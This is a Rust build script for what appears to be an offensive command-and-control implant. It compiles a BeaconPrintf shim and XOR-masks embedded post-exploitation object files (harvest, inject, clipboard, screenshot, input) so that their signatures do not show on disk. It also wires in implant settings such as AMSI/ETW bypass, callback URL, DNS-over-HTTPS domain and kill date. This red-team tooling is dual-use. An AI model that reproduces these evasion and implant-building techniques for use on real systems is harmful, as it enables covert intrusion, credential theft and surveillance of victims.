fn main() {
    // Compile the C variadic shim for BeaconPrintf.
    // On Windows targets this links via mingw; on non-Windows it still
    // compiles (BOF execution is a no-op on Linux but the tests run).
    cc::Build::new().file("csrc/bof_printf.c").warnings(true).compile("bof_printf");

    // 内嵌 BOF 目标文件打包：产物里只放逐字节 XOR 掩码后的数据，运行时由
    // bof_blob::unpack 还原。掩码函数必须与 src/bof_blob.rs 保持一致。
    // 这只抹掉磁盘上的明文签名，不是加密；随机化/密钥化不在本轮范围内。
    let out_dir = std::env::var("OUT_DIR").expect("OUT_DIR 由 Cargo 提供");
    for name in ["clipboard", "fs", "harvest", "inject", "input", "proc", "screenshot"] {
        let src = format!("bofs/{name}/{name}.o");
        println!("cargo::rerun-if-changed={src}");
        let raw = std::fs::read(&src).unwrap_or_else(|e| panic!("读取 {src} 失败: {e}"));
        let masked: Vec<u8> =
            raw.iter().enumerate().map(|(i, b)| b ^ mask_byte(i as u64)).collect();
        let dst = format!("{out_dir}/{name}.o.obf");
        std::fs::write(&dst, &masked).unwrap_or_else(|e| panic!("写入 {dst} 失败: {e}"));
    }

    // 这份列表必须与 teamserver/src/payload_builder/rust_agent/env.rs 里的
    // RUST_AGENT_BAKE_ENV_SUFFIXES 保持同步；漏掉的变量改了也不会触发重编译。
    for suffix in [
        "AMSI_ETW",
        "CALLBACK_URL",
        "DOH_DOMAIN",
        "DOH_PROVIDER",
        "INIT_SECRET",
        "INIT_SECRET_VERSION",
        "KILL_DATE",
        "LISTENER_PUB_KEY",
        "PINNED_CERT_PEM",
        "SLEEP_DELAY_MS",
        "SLEEP_JITTER",
        "USER_AGENT",
        "WORKING_HOURS",
    ] {
        println!("cargo::rerun-if-env-changed=SPECTER_{suffix}");
    }
}

/// 与 `src/bof_blob.rs` 的 `mask_byte` 逐位一致。
fn mask_byte(index: u64) -> u8 {
    const SEED: u64 = 0x51_4B_53_4D_41_52_54_00;
    let mut key = SEED ^ index.wrapping_mul(0x9E37_79B9_7F4A_7C15);
    key ^= key >> 33;
    key = key.wrapping_mul(0xFF51_AFD7_ED55_8CCD);
    key ^= key >> 33;
    (key & 0xFF) as u8
}
